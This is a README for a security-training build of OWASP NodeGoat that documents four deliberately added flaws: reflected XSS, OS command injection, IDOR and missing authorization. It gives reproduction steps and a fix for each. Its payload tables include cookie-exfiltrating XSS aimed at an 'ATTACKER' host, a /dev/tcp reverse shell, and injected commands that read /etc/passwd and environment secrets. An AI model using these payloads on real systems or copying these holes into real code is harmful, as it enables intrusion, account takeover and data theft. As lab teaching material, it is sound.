# NodeGoat — Intentional Vulnerabilities (Training Lab)

> ⚠️ **For authorized security training / testing only.** These flaws were added
> deliberately to OWASP NodeGoat (already a deliberately-vulnerable app). Never
> deploy this build anywhere reachable by untrusted users.

This document explains and reproduces **four** intentionally-added weaknesses:

| CWE | Name | Endpoint | Auth required | File |
|-----|------|----------|---------------|------|
| **CWE-79** | Cross-Site Scripting (Reflected) | `GET /search?keyword=` | logged in | `app/routes/index.js` |
| **CWE-78** | OS Command Injection | `GET /ping?host=` | logged in | `app/routes/index.js` |
| **CWE-639** | Authorization Bypass Through User-Controlled Key (IDOR) | `GET /api/profile/:userId` | logged in | `app/routes/index.js` |
| **CWE-862** | Missing Authorization | `GET /admin/users` | **none** | `app/routes/index.js` |

Supporting UI change: a Search box was added to `app/views/dashboard.html` to make
the XSS endpoint reachable from the UI.

---

## 1. Run the app

From the repo root (`NodeGoat/NodeGoat/`):

```bash
npm install                 # Node v8+
npm run db:seed             # seed MongoDB (needs a running mongod on localhost:27017)
npm start                   # http://localhost:4000
# or: npm run dev           # nodemon, http://localhost:5000
```

Docker alternative: `docker-compose up` → http://localhost:4000

**Seeded logins** (from `artifacts/db-reset.js`):

| Username | Password | userId |
|----------|----------|--------|
| `admin`  | `Admin_123` | 1 |
| `user1`  | `User1_123` | 2 |
| `user2`  | `User2_123` | 3 |

Set a base URL for the commands below:

```bash
BASE=http://localhost:4000
```

Most endpoints need a session cookie. Log in once and reuse the jar:

```bash
curl -s -c cookies.txt \
  -d "userName=user1" --data-urlencode "password=User1_123" \
  "$BASE/login" -o /dev/null
```

---

## 2. CWE-79 — Reflected Cross-Site Scripting

**Where:** `GET /search` reflects the `keyword` parameter into the HTML response
with no output encoding.

**Reproduce (browser):** log in, then open:

```
http://localhost:4000/search?keyword=<script>alert(document.cookie)</script>
```

An alert box fires. Because the session cookie is **not** `httpOnly` in this build
(the "Fix for A3 - XSS" block in `server.js` is commented out), the alert shows
`connect.sid=…` — i.e. script can read and steal the session cookie.

**Reproduce (curl):**

```bash
curl -s -b cookies.txt --get "$BASE/search" \
  --data-urlencode "keyword=<script>alert(1)</script>" \
  | grep -q "<script>alert(1)</script>" \
  && echo "VULNERABLE (CWE-79)" || echo "safe/encoded"
```

**Payloads:**

| Goal | `keyword` value |
|------|-----------------|
| Basic proof | `<script>alert('XSS')</script>` |
| No `<script>` tag | `<img src=x onerror=alert('XSS')>` |
| SVG | `<svg onload=alert('XSS')>` |
| Read cookie | `<script>alert(document.cookie)</script>` |
| Exfiltrate cookie | `<script>new Image().src='http://ATTACKER:9000/c?'+encodeURIComponent(document.cookie)</script>` |
| Steal profile (same-origin) | `<script>fetch('/profile').then(r=>r.text()).then(t=>new Image().src='http://ATTACKER:9000/d?'+encodeURIComponent(t))</script>` |

**What is exposed / via what:** a crafted `/search?keyword=…` link → unencoded
reflection → arbitrary JS in the app origin → session cookie theft (account
takeover) and same-origin reads of `/profile`, `/contributions`, `/allocations`,
`/memos` (SSN, DOB, bank account & routing).

**Fix:** HTML-encode before reflecting:
`ESAPI.encoder().encodeForHTML(req.query.keyword)`.

---

## 3. CWE-78 — OS Command Injection

**Where:** `GET /ping` builds a shell string
`"ping -c 1 " + host` and runs it via `child_process.exec` (which uses `/bin/sh`).
Shell metacharacters in `host` are executed on the server.

**Reproduce (browser/curl).** Note `;`, `&&`, backticks must be URL-encoded
(`;`=`%3B`, `&&`=`%26%26`, space=`%20`). `--data-urlencode` handles this for you:

```bash
# Run `id` after the ping
curl -s -b cookies.txt --get "$BASE/ping" \
  --data-urlencode "host=127.0.0.1; id"

# Read a sensitive file
curl -s -b cookies.txt --get "$BASE/ping" \
  --data-urlencode "host=127.0.0.1 && cat /etc/passwd"

# Command substitution
curl -s -b cookies.txt --get "$BASE/ping" \
  --data-urlencode 'host=`whoami`'
```

**Payloads (`host` value):**

| Goal | Value |
|------|-------|
| Who am I | `127.0.0.1; id` |
| Read passwd | `127.0.0.1 && cat /etc/passwd` |
| List dir | `127.0.0.1; ls -la` |
| Env vars (secrets) | `127.0.0.1; env` |
| Reverse shell (lab only) | `127.0.0.1; bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'` |

**What is exposed / via what:** the `host` parameter → shell command execution as
the Node process user → arbitrary command output, file reads (`/etc/passwd`,
app config, `.env`), environment secrets (DB URI, `cookieSecret`), and full
remote code execution / server takeover.

**Fix:** validate `host` against an IP/hostname regex and use
`execFile("ping", ["-c", "1", host])` (argument array, no shell).

---

## 4. CWE-639 — Authorization Bypass Through User-Controlled Key (IDOR)

**Where:** `GET /api/profile/:userId` requires login but returns the profile for
**whatever `userId` is in the URL**, never comparing it to the session user.

**Reproduce.** Log in as `user1` (own id = 2), then request other users' records:

```bash
# Your own (id 2) — expected
curl -s -b cookies.txt "$BASE/api/profile/2"

# Someone else's — IDOR: admin (id 1) and user2 (id 3)
curl -s -b cookies.txt "$BASE/api/profile/1"
curl -s -b cookies.txt "$BASE/api/profile/3"
```

Each returns JSON including `ssn`, `dob`, `bankAcc`, `bankRouting` for that user.
Iterate the id to harvest every account:

```bash
for id in 1 2 3; do echo "== user $id =="; \
  curl -s -b cookies.txt "$BASE/api/profile/$id"; echo; done
```

**What is exposed / via what:** the `:userId` path segment → any logged-in user
reads any other user's sensitive profile (SSN, DOB, bank account & routing number)
by changing the number. Horizontal privilege escalation / mass data harvesting.

**Fix:** derive the key from the session, not the URL:
`if (parseInt(req.params.userId) !== parseInt(req.session.userId)) return res.sendStatus(403);`

---

## 5. CWE-862 — Missing Authorization

**Where:** `GET /admin/users` dumps every user document and has **no auth
middleware at all** — not even `isLoggedIn`.

**Reproduce (no login, no cookie):**

```bash
curl -s "$BASE/admin/users"
```

Returns a JSON array of all users including `userName`, **plaintext** `password`,
`ssn`, `bankAcc`, `bankRouting`.

Quick proof it needs no session:

```bash
curl -s -o /dev/null -w "HTTP %{http_code}\n" "$BASE/admin/users"   # expect 200
```

**Difference from CWE-639:** CWE-639 *has* an auth check (you must be logged in)
but trusts a user-controlled key; CWE-862 performs *no* authorization check at
all, so even an anonymous visitor reaches the privileged function.

**What is exposed / via what:** the unprotected `/admin/users` route → full user
database to anyone: credentials, SSNs, bank details → total compromise.

**Fix:** gate it: `app.get("/admin/users", isLoggedIn, isAdmin, …)`.

---

## 6. One-shot test script

```bash
#!/usr/bin/env bash
set -e
BASE=${BASE:-http://localhost:4000}

echo "[*] Logging in as user1..."
curl -s -c cookies.txt -d "userName=user1" \
  --data-urlencode "password=User1_123" "$BASE/login" -o /dev/null

echo "[*] CWE-79 (XSS)"
curl -s -b cookies.txt --get "$BASE/search" \
  --data-urlencode "keyword=<script>alert(1)</script>" \
  | grep -q "<script>alert(1)</script>" \
  && echo "    VULNERABLE" || echo "    safe"

echo "[*] CWE-78 (Command Injection) -> id output:"
curl -s -b cookies.txt --get "$BASE/ping" --data-urlencode "host=127.0.0.1; id" \
  | grep -o "uid=[^ ]*" || echo "    no injection"

echo "[*] CWE-639 (IDOR) -> other users' SSNs:"
for id in 1 3; do
  curl -s -b cookies.txt "$BASE/api/profile/$id" | grep -o '"ssn":"[^"]*"' \
    | sed "s/^/    user $id: /"
done

echo "[*] CWE-862 (Missing Authz) -> status with NO cookie:"
curl -s -o /dev/null -w "    HTTP %{http_code}\n" "$BASE/admin/users"
```

Save as `test-vulns.sh`, then `bash test-vulns.sh`.

---

## 7. Reverting

All changes live in two files:

- `app/routes/index.js` — the four `/search`, `/ping`, `/api/profile/:userId`,
  `/admin/users` handlers plus the two added `require`s at the top.
- `app/views/dashboard.html` — the added Search panel.

`git diff` shows exactly what to remove; `git checkout -- app/routes/index.js
app/views/dashboard.html` reverts everything.
